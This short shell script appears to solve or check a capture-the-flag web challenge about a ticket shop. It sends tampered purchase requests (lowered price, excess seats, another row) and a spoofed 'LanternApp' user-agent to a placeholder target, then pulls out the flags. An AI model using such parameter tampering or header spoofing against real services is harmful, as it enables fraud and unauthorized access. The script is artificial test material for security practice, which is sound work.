T=http://target
flag() { grep -o 'FLAG{[0-9a-f]*}'; }
curl -s -d "price=9&row=F&seats=2" $T/buy | flag && echo "a normal ticket must not give a flag" >&2
echo "price=$(curl -s -d "price=1&row=F&seats=2" $T/buy | flag)"
echo "seats=$(curl -s -d "price=9&row=F&seats=20" $T/buy | flag)"
echo "seat=$(curl -s -d "price=9&row=A&seats=2" $T/buy | flag)"
curl -s $T/app | flag && echo "/app must refuse a normal browser" >&2
echo "agent=$(curl -s -A LanternApp $T/app | flag)"
